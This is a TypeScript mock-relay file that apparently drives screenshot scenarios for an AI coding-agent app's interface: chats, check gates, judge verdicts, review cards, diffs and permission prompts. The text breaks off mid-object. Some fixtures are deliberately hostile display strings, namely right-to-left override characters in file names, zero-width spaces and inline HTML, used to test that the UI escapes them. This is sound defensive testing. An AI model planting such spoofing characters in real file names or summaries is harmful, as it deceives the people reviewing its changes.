// The app against a mock relay with fixed scenarios, for the on-demand screenshots (scripts/tests/ui-shots.ps1); never built or shipped.
import { createRoot } from "react-dom/client";
import type { BringBackClash } from "../src/generated/BringBackClash";
import type { ChatEvent } from "../src/generated/ChatEvent";
import type { ChatDeletePreviewResult } from "../src/generated/ChatDeletePreviewResult";
import type { ChatSubscribeResult } from "../src/generated/ChatSubscribeResult";
import type { ChatSearchResult } from "../src/generated/ChatSearchResult";
import type { FoundLine } from "../src/generated/FoundLine";
import type { ChatInfo } from "../src/generated/ChatInfo";
import type { ChatWorkspaceParams } from "../src/generated/ChatWorkspaceParams";
import type { ProjectConfig } from "../src/generated/ProjectConfig";
import type { ProjectConfigProposal } from "../src/generated/ProjectConfigProposal";
import type { ProjectConfigStatusParams } from "../src/generated/ProjectConfigStatusParams";
import type { RulesListResult } from "../src/generated/RulesListResult";
import type { TaskGate } from "../src/generated/TaskGate";
import type { HelloResult } from "../src/generated/HelloResult";
import type { ReviewDiffResult } from "../src/generated/ReviewDiffResult";
import type { TaskChange } from "../src/generated/TaskChange";
import type { TaskChangesResult } from "../src/generated/TaskChangesResult";
import { AppStore } from "../src/model/store";
import type {
  AllowedMethod,
  BatchItem,
  DaemonStatus,
  EventBatch,
  Relay,
} from "../src/relay/types";
import { App } from "../src/ui/App";
import "../src/styles.css";
import {
  FOLDER_PATH,
  FOLDER_PATH_LONG,
  folderEvents,
  folderWorkspace,
} from "./folder";
import { soon, tellWhenReady } from "./ready";
import { STATES } from "./states";
import { planEvents } from "./plan";
import {
  HELD_PICTURES,
  PICTURE_JOBS,
  PictureWorld,
  isPictures,
  pictureEvents,
  setUpPictures,
} from "./pictures";
import { DreamWorld, dreamChats, dreamEvents, isDreams } from "./dreams";
import { MemoryWorld, isMemory, memoryChats, memoryTasks } from "./memory";

const query = new URLSearchParams(location.search);
const scenario = query.get("s") ?? "chat";
if (!(scenario in STATES)) {
  throw new Error(`no such state: ${scenario}`);
}

const HELLO: HelloResult = {
  protocolVersion: 4,
  daemonVersion: { semver: "0.1.0", buildId: "e0b0976c1f2a" },
  runningTasks: 0,
};

function info(
  chatId: string,
  folder: string,
  state: ChatInfo["state"],
  createdAt: string,
  extra: Partial<ChatInfo> = {},
): ChatInfo {
  return {
    chatId,
    projectId: `p-${folder}`,
    folder,
    kind: "chat",
    state,
    createdAt,
    lastSeq: 0,
    mode: "ask",
    pendingAsk: false,
    openTask: false,
    autoNoticeVersion: null,
    autoDegraded: [],
    workspaceState: "ready",
    model: "gemini-helium",
    provider: "gemini",
    ...extra,
  };
}

// UI-1 LY1: a folder path and a queued message of 200 characters, neither with a space.
const manyCandidates = scenario === "project-question-20";
const LONG_PATH = `E:\\${"long-folder-name-".repeat(12)}`.slice(0, 200);
const LONG_TEXT = "unbroken".repeat(25);
const longPath = ["long", "long-path"].includes(scenario);
const longText = ["long", "long-text"].includes(scenario);

// UI-1 LY7, CO4: enough chats and command to scroll, and a changed script's diff on the card.
const scroll = scenario === "scroll";
const manyChats = ["many-chats", "search-many"].includes(scenario);
// pol2 T-POL2-17: messages that couldn't be sent, in chats elsewhere and in the open one.
const notSent = scenario.startsWith("not-sent");
const inFolder = scenario.startsWith("folder-");
const openInFolder = [
  "folder-picked",
  "folder-away",
  "folder-cannot",
  "folder-list",
  "folder-list-all",
  "folder-in-the-way",
].includes(scenario);
// UI-3 U3-90: one word of 300 characters, for each place a long word can stand.
const LONG_WORD = "unbroken".repeat(38).slice(0, 300);
const LONG_COMMAND = Array.from(
  { length: 40 },
  (_, i) => `python tools/x.py --step ${String(i + 1)}`,
).join("\n");

const busy =
  [
    "chat",
    "files-card",
    "shell",
    "running",
    "long",
    "long-path",
    "long-text",
    "gate",
    "gate-judge",
    "review-running",
    "check-ask",
    "scroll",
    "init",
    "many-notices",
    "long-chat-live",
    "newest",
    "waiting-two",
    "waiting-long",
    "status-long",
    "long-content",
    "stage1-running",
    "pictures-worst",
  ].includes(scenario) || scenario.startsWith("ask-tall");
const NOTES_IN = {
  "changes-note": 1,
  "changes-notes": 3,
  "changes-leave": 3,
  "changes-moved": 3,
}[scenario];
// b4: the changes page of a held task; every other one but "changes-card" shows a finished task.
const HELD_CHANGES = ["changes-held", "changes-over"];
const gateCardWaits =
  scenario.startsWith("gate-card") ||
  ["stage1", "stage1-tall", "stage1-judge", ...HELD_CHANGES].includes(scenario);
const planWaits = planEvents(scenario) !== null && scenario !== "plan-answered";
const reviews =
  (scenario.startsWith("review") && scenario !== "review-folded") ||
  scenario === "changes-card";

const onboarding = ["setup", "onboarding", "draft", "form"].some((s) =>
  scenario.startsWith(s),
);

const chats: ChatInfo[] = isMemory(scenario)
  ? memoryChats(scenario, info)
  : isDreams(scenario)
    ? dreamChats(scenario, info)
    : onboarding
      ? [
          info("c1", "E:\\svapna", "idle", "2026-12-06T17:40:00Z"),
          ...(scenario === "setup"
            ? []
            : [
                info(
                  "ob",
                  "E:\\svapna",
                  scenario === "onboarding"
                    ? "running"
                    : scenario === "onboarding-limit"
                      ? "stopped"
                      : "idle",
                  "2026-12-06T17:30:00Z",
                  { kind: "onboarding" as const, lastSeq: 6, mode: "ask" },
                ),
              ]),
          info("c2", "E:\\svapna", "idle", "2026-12-05T11:02:00Z"),
        ]
      : scenario === "empty" || scenario === "key"
        ? []
        : [
            info(
              "c1",
              longPath
                ? LONG_PATH
                : scenario === "folder-long"
                  ? FOLDER_PATH_LONG
                  : inFolder
                    ? FOLDER_PATH
                    : "E:\\svapna",
              busy ? "running" : "idle",
              "2026-12-06T17:40:00Z",
              {
                pendingAsk:
                  ["chat", "init"].includes(scenario) ||
                  scenario.startsWith("ask-tall"),
                openTask:
                  !scenario.startsWith("review") &&
                  !scenario.startsWith("changes") &&
                  !scenario.startsWith("clash-") &&
                  (!inFolder || openInFolder) &&
                  scenario !== "new-ready",
                pendingReviewId: reviews ? "r1" : null,
                pendingGateCardId: gateCardWaits ? "card1" : null,
                ...(planWaits && { mode: "plan", waitsFor: "plan" }),
              },
            ),
            info("c2", "E:\\svapna", "idle", "2026-12-06T11:02:00Z", {
              pendingReviewId: scenario === "review" || notSent ? "r9" : null,
            }),
            info(
              "c3",
              "C:\\Users\\paril\\code\\portfolio-site-nextjs-with-a-really-long-name",
              "stopped",
              "2026-12-05T21:15:00Z",
              scenario === "not-sent-long" ? { title: LONG_TEXT } : {},
            ),
            info(
              "c4",
              "D:\\work\\payments-service",
              "interrupted",
              "2026-12-04T09:30:00Z",
              { pendingReviewId: notSent ? "r8" : null },
            ),
            info("c5", "D:\\work\\notes", "idle", "2026-12-01T08:00:00Z", {
              workspaceState: "readOnly",
            }),
            ...Array.from(
              {
                length: scroll
                  ? 40
                  : manyChats
                    ? 60
                    : scenario === "not-sent-long"
                      ? 300
                      : 0,
              },
              (_, i) =>
                info(
                  `s${String(i)}`,
                  `D:\\work\\repo-${String(i)}`,
                  "idle",
                  "2026-11-30T08:00:00Z",
                ),
            ),
          ];

const LONG_MARKDOWN = `I looked at the retry loop in \`crates/daemon/src/model.rs\`. Three things stand out:

1. The backoff ignores the **Retry-After** header.
2. \`attempt\` is never reset after a success.
3. Errors from the stream are swallowed.

| File | Lines | Change |
| --- | --- | --- |
| model.rs | 120-164 | honour Retry-After |
| stream.rs | 40-52 | surface errors |

\`\`\`rust
fn backoff(attempt: u32, retry_after: Option<Duration>) -> Duration {
    retry_after.unwrap_or_else(|| Duration::from_millis(250 * 2u64.pow(attempt)))
}
\`\`\`

I'll make the edit now. See [the RFC](https://www.rfc-editor.org/rfc/rfc9110#field.retry-after).`;

// UI-1 LY6: one column per alignment a table can ask for.
const ALIGNED_TABLE = `| none | left | centre | right |
| --- | :--- | :---: | ---: |
| a wide first cell | a wide second cell | a wide third cell | a wide last cell |`;

// B1 HL: the languages svapna's users meet most, a block without a language, and one still being written.
const CODE_ANSWER = `The parts that change:

\`\`\`ts
// Waits as long as the server asks for.
export async function retry(attempt: number): Promise<string> {
  const wait = attempt === 0 ? 250 : 2 ** attempt;
  return await call(\`/v1/models?try=\${String(wait)}\`, { signal: null });
}
\`\`\`

\`\`\`python
@dataclass
class Retry:
    """How often a call is tried again."""
    attempts: int = 5

    def wait(self, attempt: int) -> float:
        return min(30.0, 0.25 * 2 ** attempt)  # seconds
\`\`\`

\`\`\`powershell
Get-ChildItem -Path "E:\\svapna" -Recurse | Where-Object { $_.Length -gt 1MB }
\`\`\`

\`\`\`diff
- let wait = 250;
+ let wait = retry_after.unwrap_or(250);
\`\`\`

\`\`\`
plain text, no language named
\`\`\`

\`\`\`json
{ "retries": 5, "jitter": true, "note": "still being written`;

const PROPOSAL: ProjectConfigProposal = {
  test: [
    { name: "unit", command: "cargo test --workspace" },
    { name: "app", command: "pnpm --dir app test" },
  ],
  constraint: [
    {
      name: "lint\u202E",
      command: "cargo clippy --all-targets -- -D warnings",
    },
  ],
  testFiles: ["**/tests/**", "app/src/tests/**"],
  checkConfig: ["clippy.toml"],
  criticalPaths: ["crates/policy/**"],
  install: "pnpm --dir app install --frozen-lockfile",
  copyIgnored: [".env"],
};

function onboardingEvents(): ChatEvent[] {
  const start: ChatEvent[] = [
    { type: "taskState", taskId: "t9", state: "running" },
    {
      type: "harnessNote",
      taskId: "t9",
      kind: "onboardingListing",
      text: "src/main.rs",
    },
  ];
  if (scenario === "onboarding") {
    return start;
  }
  const lastCall: ChatEvent = {
    type: "harnessNote",
    taskId: "t9",
    kind: "onboardingLastCall",
    text: "Finish now.",
  };
  return scenario === "onboarding-limit"
    ? [
        ...start,
        lastCall,
        {
          type: "error",
          kind: "onboardingLimit",
          message:
            "The setup run ended without a draft. You can run it again from this project's settings.",
        },
      ]
    : [
        ...start,
        lastCall,
        {
          type: "onboardingProposal",
          taskId: "t9",
          callId: "k9",
          proposal: PROPOSAL,
        },
      ];
}

const FAILED_GATE: TaskGate = {
  runs: 2,
  failedRuns: 2,
  last: "failed",
  layers: [
    {
      layer: "tests",
      state: "passed",
      checks: [
        { name: "unit", result: "passed", exitCode: 0, durationMs: 84_000 },
        { name: "app", result: "passed", exitCode: 0, durationMs: 12_400 },
      ],
    },
    {
      layer: "constraints",
      state: "failed",
      checks: [
        {
          name: "lint\u202E",
          result: "failed",
          exitCode: 101,
          durationMs: 9000,
        },
      ],
    },
  ],
  changedByChecks: [],
  surface: null,
};

// UI-3 U3-26, U3-27: six failed checks of 80 characters, or one of 200.
const longNames =
  scenario === "gate-strip-long"
    ? Array.from({ length: 6 }, (_, i) => `check-${String(i)}-`.padEnd(80, "n"))
    : scenario === "gate-card-long"
      ? ["check-".padEnd(200, "n")]
      : [];
if (longNames.length > 0) {
  FAILED_GATE.layers = [
    {
      layer: "constraints",
      state: "failed",
      checks: longNames.map((name) => ({
        name,
        result: "failed",
        exitCode: 101,
        durationMs: 9000,
      })),
    },
  ];
}

// UI-3 U3-83: a judge's reason of 200 lines.
if (scenario === "gate-card-judge") {
  FAILED_GATE.layers.push({
    layer: "completion",
    state: "failed",
    checks: [],
    verdict: {
      result: "notDone",
      model: "judge",
      source: "completionJudge",
      reasons: Array.from(
        { length: 200 },
        (_, i) => `Reason line ${String(i + 1)}.`,
      ).join("\n"),
    },
  });
}

const PASSED_GATE: TaskGate = {
  runs: 2,
  failedRuns: 1,
  last: "passed",
  layers: [
    {
      layer: "tests",
      state: "notRun",
      reason: "denied",
      checks: [
        { name: "unit", result: "passed", exitCode: 0, durationMs: 84_000 },
      ],
    },
    {
      layer: "constraints",
      state: "passed",
      checks: [
        { name: "lint", result: "passed", exitCode: 0, durationMs: 9000 },
      ],
    },
    {
      layer: "completion",
      state: "disputed",
      checks: [],
      verdict: {
        result: "notDone",
        reasons:
          "The new test never sends a Retry-After header.\nSee [the docs](http://example.com) <b>now</b>.",
        source: "completionJudge",
        model: "judge",
      },
    },
  ],
  changedByChecks: [{ path: "crates/daemon/Cargo.lock", status: "modified" }],
  surface: { flag: "weakening", causes: [{ edit: "inApp" }] },
};

function finishTask(run: number, failed: boolean): ChatEvent[] {
  const callId = `f${String(run)}`;
  return [
    {
      type: "toolCall",
      messageId: `mf${String(run)}`,
      partIndex: 0,
      callId,
      name: "finish_task",
      args: { summary: "The backoff now honours Retry-After." },
    },
    { type: "gateStarted", taskId: "t1", run, callId },
    ...(failed
      ? [
          {
            type: "gateFinished" as const,
            taskId: "t1",
            run,
            result: "failed" as const,
            layers: FAILED_GATE.layers,
          },
          {
            type: "toolResult" as const,
            callId,
            name: "finish_task",
            outcome: "error" as const,
            display: "checks failed: lint",
          },
        ]
      : []),
  ];
}

function gateEvents(): ChatEvent[] {
  const start: ChatEvent[] = [
    {
      type: "userMessage",
      messageId: "u1",
      spans: [
        { text: "Make the backoff honour Retry-After.", origin: "typed" },
      ],
    },
    { type: "taskState", taskId: "t1", state: "running" },
    ...finishTask(1, true),
    {
      type: "harnessNote",
      taskId: "t1",
      kind: "gateRetry",
      text: "Try again.",
    },
  ];
  if (scenario === "gate" || scenario === "gate-judge") {
    return [
      ...start,
      ...finishTask(2, false),
      scenario === "gate"
        ? {
            type: "gateProgress",
            taskId: "t1",
            run: 2,
            layer: "tests",
            name: "unit",
            index: 2,
            count: 3,
          }
        : { type: "gateProgress", taskId: "t1", run: 2, layer: "completion" },
    ];
  }
  if (scenario.startsWith("gate-card")) {
    return [
      ...start,
      ...finishTask(2, true),
      {
        type: "gateCard",
        taskId: "t1",
        cardId: "card1",
        failedRuns: 2,
        allowance: 2,
        plan: "unavailable",
      },
      { type: "taskState", taskId: "t1", state: "waiting" },
      ...Array.from(
        { length: scenario === "gate-card-far" ? 60 : 0 },
        (_, i): ChatEvent => ({
          type: "harnessNote",
          taskId: "t1",
          text: `Note ${String(i + 1)}`,
        }),
      ),
    ];
  }
  const done = (taskId: string, gate: TaskGate): ChatEvent => ({
    type: "taskFinished",
    taskId,
    by: gate.last === "failed" ? "user" : "agent",
    closedAs: "done",
    commit: "9f3c2a1b7e",
    filesChanged: 2,
    checks: "ran",
    gate,
    flags: [],
    usage: {
      agent: {
        calls: 14,
        inputTokens: 182_000,
        cachedInputTokens: 96_000,
        outputTokens: 4100,
      },
      judge: {
        calls: 0,
        escalations: 0,
        inputTokens: 0,
        cachedInputTokens: 0,
        outputTokens: 0,
      },
      completionJudge: {
        calls: 2,
        inputTokens: 21_000,
        cachedInputTokens: null,
        outputTokens: 310,
      },
    },
  });
  const both: ChatEvent[] = [
    ...start,
    done("t1", FAILED_GATE),
    {
      type: "userMessage",
      messageId: "u2",
      spans: [{ text: "Now add a test for it.", origin: "typed" }],
    },
    { type: "taskState", taskId: "t2", state: "running" },
    done("t2", PASSED_GATE),
  ];
  return scenario.startsWith("review") || reviews
    ? [...both, ...reviewEvents()]
    : both;
}

// UI-2 stage 1: times, file lists, labels, a call without counts, and a gate card with its check's output or the judge's reasons.
// Notes go on the newest task only, so the one after it is left out.
function stage1(): [string, ChatEvent][] {
  const all = stage1Tasks();
  const end = all.findIndex(([, event]) => event.type === "taskFinished");
  return NOTES_IN === undefined ? all : all.slice(0, end + 1);
}

function stage1Tasks(): [string, ChatEvent][] {
  const tall = scenario === "stage1-tall";
  const judge = scenario === "stage1-judge";
  const settled =
    scenario === "stage1-settled" ||
    (scenario.startsWith("changes") && !gateCardWaits);
  const call = (
    at: string,
    callId: string,
    name: string,
    args: Record<string, string>,
    label: string,
    display?: string,
  ): [string, ChatEvent][] => [
    [
      at,
      {
        type: "toolCall",
        messageId: `m${callId}`,
        partIndex: 0,
        callId,
        name,
        args,
        label,
      },
    ],
    ...(display === undefined
      ? []
      : [
          [
            at,
            { type: "toolResult", callId, name, outcome: "ok", display },
          ] as [string, ChatEvent],
        ]),
  ];
  const answer = (
    at: string,
    messageId: string,
    text: string,
  ): [string, ChatEvent][] => [
    [at, { type: "messageStarted", messageId, role: "model" }],
    [at, { type: "textDelta", messageId, partIndex: 0, text }],
    [at, { type: "partEnd", messageId, partIndex: 0 }],
  ];
  const files = Array.from({ length: tall ? 100 : 7 }, (_, i) => ({
    path: tall
      ? `crates/part-${String(i)}/src/${"deep/".repeat(12)}lib.rs`
      : `src/${["backoff", "stream", "retry", "limits", "clock", "old_retry", "lib"][i] ?? ""}.rs`,
    status: (["modified", "added", "modified", "added", "modified", "deleted"][
      i % 6
    ] ?? "modified") as "added" | "modified" | "deleted",
  }));
  const output = Array.from({ length: 19 }, (_, i) =>
    i % 4 === 0
      ? `error[E0308]: mismatched types in backoff::tests::case_${String(i)}`
      : `   --> src/backoff.rs:${String(40 + i)}:9`,
  );
  // P2.5 AO4: a question answered, closed with no line, and the next one asked right after it.
  if (scenario === "stage1-answered") {
    const ask = (
      at: string,
      n: string,
      text: string,
    ): [string, ChatEvent][] => [
      [
        at,
        {
          type: "userMessage",
          messageId: `u${n}`,
          spans: [{ text, origin: "typed" }],
        },
      ],
      [at, { type: "taskState", taskId: `t${n}`, state: "running" }],
    ];
    const closed = (at: string, taskId: string): [string, ChatEvent][] => [
      [
        at,
        {
          type: "taskFinished",
          taskId,
          by: "harness",
          closedAs: "done",
          filesChanged: 0,
          checks: "noneRan",
          flags: [],
        },
      ],
      [at, { type: "taskState", taskId, state: "finished" }],
    ];
    return [
      ...ask("2026-12-22T11:40:00Z", "1", "How long does the backoff wait?"),
      ...call(
        "2026-12-22T11:40:20Z",
        "a1",
        "read_file",
        { path: "src/backoff.rs" },
        "Reading src/backoff.rs…",
        "Read src/backoff.rs (220 lines)",
      ),
      ...answer(
        "2026-12-22T11:40:50Z",
        "m1",
        "It starts at 1 second and doubles after each failure, up to 60 seconds. A `Retry-After` header wins when it asks for longer.\n\nThe steps are in `next_wait` in `src/backoff.rs`.",
      ),
      ...closed("2026-12-22T11:40:51Z", "t1"),
      ...ask("2026-12-22T11:42:00Z", "2", "And when the header is missing?"),
      ...answer(
        "2026-12-22T11:42:20Z",
        "m2",
        "Then only the doubling counts: 1, 2, 4, 8 seconds and so on.",
      ),
      ...closed("2026-12-22T11:42:21Z", "t2"),
    ];
  }
  return [
    [
      "2026-12-22T11:40:00Z",
      {
        type: "userMessage",
        messageId: "u1",
        spans: [
          { text: "Make the backoff honour Retry-After.", origin: "typed" },
        ],
      },
    ],
    [
      "2026-12-22T11:40:01Z",
      { type: "taskState", taskId: "t1", state: "running" },
    ],
    ...call(
      "2026-12-22T11:40:20Z",
      "a1",
      "read_file",
      { path: "src/backoff.rs" },
      "Reading src/backoff.rs…",
      "Read src/backoff.rs (220 lines)",
    ),
    ...call(
      "2026-12-22T11:41:00Z",
      "a2",
      "edit_file",
      { path: "src/backoff.rs" },
      "Editing src/backoff.rs…",
      "Edited src/backoff.rs",
    ),
    ...answer(
      "2026-12-22T11:43:10Z",
      "m1",
      `The backoff now waits for as long as \`Retry-After\` says, and falls back to the old steps without it.${settled ? " It is in `src/backoff.rs`." : ""}`,
    ),
    [
      "2026-12-22T11:44:00Z",
      {
        type: "taskFinished",
        taskId: "t1",
        by: "agent",
        closedAs: "done",
        commit: "9f3c2a1b7e",
        filesChanged: tall ? 120 : 7,
        files,
        ...(tall && { filesMore: 20 }),
        checks: "ran",
        gate: settled
          ? {
              ...PASSED_GATE,
              surface: null,
              layers: PASSED_GATE.layers.slice(1, 2),
            }
          : PASSED_GATE,
        flags: [],
        usage: {
          agent: {
            calls: 11,
            inputTokens: 138_000,
            cachedInputTokens: 57_500,
            outputTokens: 25_600,
            unknownCalls: 1,
          },
          judge: {
            calls: 0,
            escalations: 0,
            inputTokens: 0,
            cachedInputTokens: 0,
            outputTokens: 0,
          },
          completionJudge: {
            calls: 2,
            inputTokens: 21_000,
            cachedInputTokens: 0,
            outputTokens: 310,
          },
        },
      },
    ],
    // P2.6 T1a: with its changes back, the task is one folded line.
    ...(settled
      ? ([
          [
            "2026-12-22T11:44:01Z",
            {
              type: "taskBroughtBack",
              taskIds: ["t1"],
              branch: "main",
              paths: files.map((f) => f.path),
            },
          ],
        ] satisfies [string, ChatEvent][])
      : []),
    [
      "2026-12-23T04:05:00Z",
      {
        type: "userMessage",
        messageId: "u2",
        spans: [{ text: "Now add a test for it.", origin: "typed" }],
      },
    ],
    [
      "2026-12-23T04:05:01Z",
      { type: "taskState", taskId: "t2", state: "running" },
    ],
    ...call(
      "2026-12-23T04:06:00Z",
      "b1",
      "write_file",
      { path: "src/backoff/tests.rs" },
      "Writing src/backoff/tests.rs…",
      "Wrote src/backoff/tests.rs",
    ),
    ...(scenario === "stage1-running"
      ? call(
          "2026-12-23T04:07:00Z",
          "b2",
          "run_shell",
          { command: "cargo test -p backoff" },
          "Running cargo test -p backoff…",
        )
      : ([
          [
            "2026-12-23T04:09:00Z",
            {
              type: "gateFinished",
              taskId: "t2",
              run: 3,
              result: "failed",
              layers: [
                judge
                  ? {
                      layer: "completion",
                      state: "failed",
                      checks: [],
                      verdict: {
                        result: "notDone",
                        model: "judge",
                        source: "completionJudge",
                        reasons:
                          "The new test never sends a Retry-After header, so it passes with the old code too.",
                      },
                    }
                  : {
                      layer: "tests",
                      state: "failed",
                      checks: [
                        {
                          name: tall ? "unit-".padEnd(200, "n") : "unit",
                          result: "failed",
                          exitCode: 101,
                          durationMs: 12_000,
                        },
                      ],
                    },
              ],
              failed: judge
                ? { layer: "completion" }
                : {
                    layer: "tests",
                    name: tall ? "unit-".padEnd(200, "n") : "unit",
                  },
              ...(!judge && {
                failedOutput: {
                  text: [
                    ...output,
                    tall
                      ? "x".repeat(1200)
                      : "error: could not compile `backoff` (5 errors)",
                  ].join("\n"),
                  cut: true,
                },
              }),
            },
          ],
          [
            "2026-12-23T04:09:01Z",
            {
              type: "gateCard",
              taskId: "t2",
              cardId: "card1",
              failedRuns: 3,
              allowance: 2,
              plan: tall ? "unavailable" : "shown",
              filesChanged: 7,
            },
          ],
          [
            "2026-12-23T04:09:01Z",
            { type: "taskState", taskId: "t2", state: "waiting" },
          ],
        ] as [string, ChatEvent][])),
  ];
}
const isStage1 =
  scenario.startsWith("stage1") || (scenario.startsWith("changes") && !reviews);

function storedAt(at: number): { storedAt?: string } {
  const stored = isStage1 ? stage1()[at]?.[0] : undefined;
  return stored === undefined ? {} : { storedAt: stored };
}

// UI-3 U3-27: 100 reasons' paths, 20 tasks and a summary with everything that must show escaped.
const HOSTILE = "a\u202Eb\u200Bc <b>d</b> [x](http://x)";
function fullReviewCard(): ChatEvent {
  return {
    type: "reviewCard",
    cardId: "r1",
    taskIds: Array.from({ length: 20 }, (_, i) => `t${String(i)}`),
    baseCommit: "e0b0976c1f",
    headCommit: "9f3c2a1b7e",
    mode: "ask",
    level: "inspect",
    reasons: [
      {
        row: "criticalPath",
        level: "inspect",
        paths: Array.from(
          { length: 100 },
          (_, i) => `crates/part-${String(i)}/src/${"deep/".repeat(12)}lib.rs`,
        ),
        omitted: 0,
      },
    ],
    tasks: Array.from({ length: 20 }, (_, i) => ({
      taskId: `t${String(i)}`,
      level: "approve",
      summary: HOSTILE,
      agentReview: null,
    })),
    sections: [
      {
        id: "rest",
        kind: "rest",
        flagged: false,
        paths: [{ path: "docs/a.md", status: "modified" }],
        omitted: 0,
      },
    ],
  };
}

function reviewCard(cardId: string, taskIds: string[]): ChatEvent {
  const inspect = scenario !== "review" && scenario !== "review-running";
  const flagged = inspect && scenario !== "review-whole";
  return {
    type: "reviewCard",
    cardId,
    taskIds,
    baseCommit: "e0b0976c1f",
    headCommit: "9f3c2a1b7e",
    mode: "ask",
    level: inspect ? "inspect" : "approve",
    reasons: [
      ...(flagged
        ? [
            {
              row: "criticalPath" as const,
              level: "inspect" as const,
              paths: [
                "crates/daemon/src/model.rs",
                "crates/daemon/src/\u202Esr.rs",
              ],
              omitted: 1,
            },
          ]
        : []),
      {
        row: "testChange",
        level: "approve",
        paths: ["tests/retry.rs"],
        omitted: 0,
      },
      { row: "copiedPathLeftOut", level: "approve" },
      { row: "struggle", level: "approve", detail: "failedRuns" },
      { row: "agent", level: "approve", detail: "approve" },
    ],
    tasks: [
      {
        taskId: "t1",
        level: "approve",
        summary: "The backoff now honours Retry-After.",
        agentReview: null,
      },
      {
        taskId: "t2",
        level: "approve",
        summary:
          "Added a test for the backoff.\nIt covers a missing header and <b>a bad one</b>.",
        agentReview: { level: "approve", reason: "The timing is a guess." },
      },
    ].filter((t) => taskIds.includes(t.taskId)) as Extract<
      ChatEvent,
      { type: "reviewCard" }
    >["tasks"],
    sections: [
      ...(flagged
        ? [
            {
              id: "criticalPaths",
              kind: "criticalPaths" as const,
              flagged: true,
              paths: [
                {
                  path: "crates/daemon/src/model.rs",
                  status: "modified" as const,
                },
                {
                  path: "crates/daemon/src/\u202Esr.rs",
                  status: "added" as const,
                },
              ],
              omitted: scenario === "review-left-out" ? 7 : 0,
            },
          ]
        : []),
      {
        id: "testsAndCheckConfig",
        kind: "testsAndCheckConfig",
        flagged: false,
        paths: [{ path: "tests/retry.rs", status: "modified" }],
        omitted: 0,
      },
      {
        id: "rest",
        kind: "rest",
        flagged: false,
        paths: [
          { path: ".env.example", status: "modified" },
          { path: "assets/logo.png", status: "added" },
          { path: "scripts/run.sh", status: "modified" },
          { path: "docs/gone.md", status: "deleted" },
        ],
        omitted: 12,
      },
    ],
  };
}

function reviewEvents(): ChatEvent[] {
  if (scenario === "review-full") {
    return [fullReviewCard()];
  }
  return scenario === "review-folded"
    ? [
        reviewCard("r0", ["t1"]),
        reviewCard("r1", ["t1", "t2"]),
        { type: "reviewCardAnswered", cardId: "r1", answer: "keep" },
      ]
    : [reviewCard("r1", ["t1", "t2"])];
}

declare global {
  interface Window {
    // A layout check's own diffs, by path.
    diffTexts?: Record<string, string>;
  }
}

const PATCH = `diff --git a/crates/daemon/src/model.rs b/crates/daemon/src/model.rs
index 3f1c2aa..9b0d1ce 100644
--- a/crates/daemon/src/model.rs
+++ b/crates/daemon/src/model.rs
@@ -118,7 +118,7 @@ impl Model {
     fn backoff(attempt: u32, retry_after: Option<Duration>) -> Duration {
-        Duration::from_millis(250 * 2u64.pow(attempt))
+        retry_after.unwrap_or_else(|| Duration::from_millis(250 * 2u64.pow(attempt)))\u200B
     }
`;

function reviewDiff(p: { path: string; reveal?: boolean }): ReviewDiffResult {
  const base = {
    path: p.path,
    status: "modified" as const,
    binary: false,
    secret: false,
    cut: false,
  };
  const text = window.diffTexts?.[p.path];
  if (text !== undefined) {
    return { ...base, text };
  }
  if (p.path.startsWith(".env")) {
    return p.reveal === true
      ? { ...base, secret: true, text: PATCH }
      : { ...base, secret: true };
  }
  if (p.path.endsWith(".png")) {
    return { ...base, binary: true };
  }
  if (p.path.endsWith(".sh")) {
    return {
      ...base,
      text: `diff --git a/${p.path} b/${p.path}\nold mode 100644\nnew mode 100755\n`,
    };
  }
  if (scenario === "review-tall") {
    return {
      ...base,
      text: PATCH + "+ added line\n".repeat(300) + `+${"wide ".repeat(80)}\n`,
    };
  }
  return { ...base, text: PATCH, cut: p.path.startsWith("tests/") };
}

const copyGone = () =>
  Object.assign(new Error("readOnly"), {
    code: -32602,
    data: { reason: "readOnly" },
  });

const DEEP_PATH = `crates/${"a-very-deep-folder/".repeat(10)}model.rs`;

function changedFiles(): TaskChange[] {
  if (scenario === "changes-many") {
    return Array.from({ length: 300 }, (_, i) => ({
      path: `crates/part-${String(i)}/src/lib.rs`,
      status: "modified",
      added: i,
      removed: i % 3,
    }));
  }
  const files: TaskChange[] = [
    {
      path: "crates/daemon/src/model.rs",
      status: "modified",
      added: 12,
      removed: 3,
    },
    { path: "src/backoff.rs", status: "modified", added: 12, removed: 3 },
    { path: "src/stream.rs", status: "added", added: 48, removed: 0 },
    { path: "deploy/.env", status: "modified", hidden: "secretName" },
    { path: "private/notes.md", status: "modified", hidden: "denyRule" },
    { path: "settings.txt", status: "added", hidden: "besideHidden" },
    { path: "assets/logo.png", status: "added" },
    { path: "docs/gone.md", status: "deleted", added: 0, removed: 9 },
  ];
  return scenario === "changes-long"
    ? [{ path: DEEP_PATH, status: "modified", added: 6, removed: 2 }, ...files]
    : files;
}

function taskChanges(from: number): TaskChangesResult {
  const files = changedFiles();
  return { files: files.slice(from, from + 100), total: files.length };
}

const LONG_LINES = `diff --git a/x b/x
index 3f1c2aa..9b0d1ce 100644
--- a/x
+++ b/x
@@ -1,4 +1,4 @@
 fn start() {
-    let all = "${"word ".repeat(400)}";
+    let all = "${"w".repeat(2000)}";
 }
@@ -118,5 +118,6 @@ impl Model {
     async fn send(&self, req: Request) -> Result<Response> {
         for attempt in 0..self.retries {
-            let wait = backoff(attempt);
+            let wait = backoff(attempt, retry_after(&resp));
+            tracing::debug!(?wait, "rate limited");
             sleep(wait).await;
         }
\\ No newline at end of file
`;

function taskDiff(p: { path: string; reveal?: boolean }): ReviewDiffResult {
  const file = changedFiles().find(({ path }) => path === p.path);
  const hidden = file?.hidden ?? null;
  const base = {
    path: p.path,
    status: file?.status ?? "modified",
    binary: p.path.endsWith(".png"),
    secret: hidden === "secretName",
    hidden,
    cut: false,
  };
  return base.binary || (hidden !== null && p.reveal !== true)
    ? base
    : { ...base, text: LONG_LINES + "+ added line\n".repeat(60) };
}

// UI-3 U3-85 to U3-89: a 60-line command with a long reason; its rule is "none", "word" (1,000 characters with no space, in the reason too) or some words.
const TALL_COMMAND = Array.from(
  { length: 60 },
  (_, i) => `node tools/step.mjs --number ${String(i + 1)}`,
).join("\n");

function tallRule(rule: string): string | null {
  return rule === "none"
    ? null
    : rule === "word"
      ? `run ${HOSTILE.replaceAll(" ", "")}`.padEnd(1000, "w")
      : `run node${" tool".repeat(Number(rule))}`;
}

function tallAsk(rule: string): ChatEvent {
  const alwaysAllow = tallRule(rule);
  return {
    type: "permissionAsked",
    askId: "tall1",
    callId: "k4",
    tool: "run_shell",
    summary: TALL_COMMAND,
    reasons: ["defaultAsk"],
    alwaysAllow,
    offers:
